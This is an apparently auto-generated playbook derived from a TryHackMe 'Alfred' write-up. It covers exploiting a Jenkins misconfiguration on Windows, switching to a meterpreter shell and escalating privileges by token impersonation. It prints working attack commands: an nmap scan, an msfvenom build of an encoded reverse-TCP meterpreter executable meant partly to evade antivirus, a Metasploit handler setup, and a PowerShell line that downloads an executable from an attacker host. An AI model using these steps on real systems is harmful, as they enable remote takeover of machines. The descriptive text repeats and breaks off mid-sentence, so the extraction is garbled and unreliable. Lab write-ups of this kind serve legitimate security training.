# Alfred

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-388DB782546831D3`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Alfred.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Alfred.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

In this room, we'll learn how to exploit a common misconfiguration on a widely used automation server(Jenkins - This tool is used to create continuous integration/continuous development pipelines that allow developers to automatically deploy their code once they made change to it). After which, we'll use an interesting privilege escalation method to get full system access. Since this is a Windows application, we'll be using Nishang to gain initial access. The repository contains a useful set of scripts for initial access, enumeration and privilege escalation. In this case, we'll be using the reverse shell scripts Please note that this machine does not respond to ping (ICMP) and may take a fe

## Concept

In this room, we'll learn how to exploit a common misconfiguration on a widely used automation server(Jenkins - This tool is used to create continuous integration/continuous development pipelines that allow developers to automatically deploy their code once they made change to it). After which, we'll use an interesting privilege escalation method to get full system access. Since this is a Windows application, we'll be using Nishang to gain initial access. The repository contains a useful set of scripts for initial access, enumeration and privilege escalation. In this case, we'll be using the reverse shell scripts Please note that this machine does not respond to ping (ICMP) and may take a fe

## Objective

Reproduce the documented solution for Alfred and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Initial Access
- Switching Shells
- Privilege Escalation

## Tools

nmap, wget, netcat, python, file, radare2

## Phases

### exploitation: Initial Access

In this room, we'll learn how to exploit a common misconfiguration on a widely used automation server(Jenkins - This tool is used to create continuous integration/continuous development pipelines that allow developers to automatically deploy their code once they made change to it). After which, we'll use an interesting privilege escalation method to get full system access. Since this is a Windows application, we'll be using Nishang to gain initial access. The repository contains a useful set of

**Expected:** ┌──(kali㉿kali)-[~]
└─$ sudo nmap -sC -sV -T4 -A -Pn -sS -n -O {target_ip}  
[sudo] password for kali: 
Starting Nmap 7.92 ( https://nmap.org ) at 2022-09-27 11:47 EDT
Nmap scan report for {target_ip}
Host is up (0.20s latency).
Not shown: 997 filtered tcp ports (no-response)
PORT     STATE SERVICE    VERSION
80/tcp   open  http       Microsoft IIS httpd 7.5
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Microsoft-IIS/7.5
3389/tcp open  tcpwrapped
|_ssl-date: 2022-09-27T15:48:04+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=alfred
| Not valid before: 2022-09-26T14:55:40
|_Not valid after:  2023-03-28T14:55:40
8080/tcp open  http       Jetty 9.4.z-SNAPSHOT
| http-robots.txt: 1 disallowed entry 
|_/
|_http-title: Site doesn't have a title (text/html;charset=utf-8).
|_http-server-header: Jetty(9.4.z-SNAPSHOT)
Warning: OSScan results may be unreliable because we could not find at least 1 open

### exploitation: Switching Shells

To make the privilege escalation easier, let's switch to a meterpreter shell using the following process. Use msfvenom to create the a windows meterpreter reverse shell using the following payload msfvenom -p windows/meterpreter/reverse_tcp -a x86 --encoder x86/shikata_ga_nai LHOST=[IP] LPORT=[PORT] -f exe -o [SHELL NAME].exe This payload generates an encoded x86-64 reverse tcp meterpreter payload. Payloads are usually encoded to ensure that they are transmitted correctly, and also to evade anti

**Expected:** ┌──(kali㉿kali)-[~/alfred]
└─$ msfvenom -p windows/meterpreter/reverse_tcp -a x86 --encoder x86/shikata_ga_nai LHOST={target_ip} LPORT=1234 -f exe -o nishang.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
Found 1 compatible encoders
Attempting to encode payload with 1 iterations of x86/shikata_ga_nai
x86/shikata_ga_nai succeeded with size 381 (iteration=0)
x86/shikata_ga_nai chosen with final size 381
Payload size: 381 bytes
Final size of exe file: 73802 bytes
Saved as: nishang.exe

### privilege_escalation: Privilege Escalation

Now that we have initial access, let's use token impersonation to gain system access. Windows uses tokens to ensure that accounts have the right privileges to carry out particular actions. Account tokens are assigned to an account when users log in or are authenticated. This is usually done by LSASS.exe(think of this as an authentication process). This access token consists of: user SIDs(security identifier) group SIDs privileges amongst other things. More detailed information can be found here.

**Expected:** ┌──(kali㉿kali)-[~/alfred]
└─$ msfconsole -q
msf6 > use exploit/multi/handler
[*] Using configured payload generic/shell_reverse_tcp
msf6 exploit(multi/handler) > set PAYLOAD windows/meterpreter/reverse_tcp
PAYLOAD => windows/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST {target_ip}
LHOST => {target_ip}
msf6 exploit(multi/handler) > set LPORT 1234
LPORT => 1234
msf6 exploit(multi/handler) > run

[*] Started reverse TCP handler on {target_ip}:1234 
[*] Sending stage (175686 bytes) to {target_ip}

in jenkins

powershell "(New-Object System.Net.WebClient).Downloadfile('http://{target_ip}:1234/nishang.exe','nishang.exe')"

however fails

Let’s use a different approach to directly upload a reverse shell

Let’s rather use exploit/multi/script/web_delivery. 

┌──(kali㉿kali)-[~/alfred]
└─$ msfconsole -q
msf6 > use exploit/multi/script/web_delivery
[*] Using configured payload python/meterpreter/reverse_tcp
msf6 exploit(multi/script/web_delivery) > set PAYLOAD windows/met

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Alfred.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Alfred.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
